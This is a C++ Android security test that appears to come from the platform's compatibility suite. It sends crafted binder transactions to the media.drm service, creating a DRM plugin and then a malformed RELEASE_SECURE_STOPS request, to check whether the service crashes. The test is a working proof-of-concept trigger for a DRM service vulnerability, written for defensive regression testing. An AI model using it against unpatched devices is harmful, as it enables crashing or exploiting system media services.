/**
 * Copyright (C) 2019 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
#include <binder/IBinder.h>
#include <binder/IServiceManager.h>
#include <binder/Parcel.h>

#include "../includes/common.h"
using namespace android;
namespace {
enum {
  INIT_CHECK = IBinder::FIRST_CALL_TRANSACTION,
  IS_CRYPTO_SUPPORTED,
  CREATE_PLUGIN,
  DESTROY_PLUGIN,
  OPEN_SESSION,
  CLOSE_SESSION,
  GET_KEY_REQUEST,
  PROVIDE_KEY_RESPONSE,
  REMOVE_KEYS,
  RESTORE_KEYS,
  QUERY_KEY_STATUS,
  GET_PROVISION_REQUEST,
  PROVIDE_PROVISION_RESPONSE,
  GET_SECURE_STOPS,
  RELEASE_SECURE_STOPS,
  GET_PROPERTY_STRING,
  GET_PROPERTY_BYTE_ARRAY,
  SET_PROPERTY_STRING,
  SET_PROPERTY_BYTE_ARRAY,
  GET_METRICS,
  SET_CIPHER_ALGORITHM,
  SET_MAC_ALGORITHM,
  ENCRYPT,
  DECRYPT,
  SIGN,
  SIGN_RSA,
  VERIFY,
  SET_LISTENER,
  GET_SECURE_STOP,
  REMOVE_ALL_SECURE_STOPS,
  GET_HDCP_LEVELS,
  GET_NUMBER_OF_SESSIONS,
  GET_SECURITY_LEVEL,
  REMOVE_SECURE_STOP,
  GET_SECURE_STOP_IDS,
  GET_OFFLINE_LICENSE_KEYSET_IDS,
  REMOVE_OFFLINE_LICENSE,
  GET_OFFLINE_LICENSE_STATE
};
enum {
  MAKE_CRYPTO = IBinder::FIRST_CALL_TRANSACTION,
  MAKE_DRM,
};
}  // namespace
static void handler(int) {
  ALOGI("Good, the test condition has been triggered");
  exit(EXIT_VULNERABLE);
}
int main() {
  signal(SIGABRT, handler);
  sp<IServiceManager> sm = defaultServiceManager();
  sp<IBinder> service = sm->getService(String16("media.drm"));
  if (service == nullptr) {
    ALOGE("service null!\n");
    return EXIT_FAILURE;
  }
  Parcel data, reply;
  data.writeInterfaceToken(String16("android.media.IMediaDrmService"));
  service->transact(MAKE_DRM, data, &reply);
  sp<IBinder> drm = reply.readStrongBinder();
  if (drm == nullptr) {
    ALOGE("drm null!\n");
    return EXIT_FAILURE;
  }
  data.freeData();
  reply.freeData();
  uint8_t uuid[16] = {0xE2, 0x71, 0x9D, 0x58, 0xA9, 0x85, 0xB3, 0xC9,
                      0x78, 0x1A, 0xB0, 0x30, 0xAF, 0x78, 0xD3, 0x0E};
  data.writeInterfaceToken(String16("android.drm.IDrm"));
  data.write(uuid, 16);
  data.writeString8(String8("test123"));
  drm->transact(CREATE_PLUGIN, data, &reply);
  data.freeData();
  reply.freeData();
  uint8_t test[1] = {1};
  data.writeInterfaceToken(String16("android.drm.IDrm"));
  data.writeInt32(1);
  data.write(test, 1);
  drm->transact(RELEASE_SECURE_STOPS, data, &reply);
  return EXIT_SUCCESS;
}
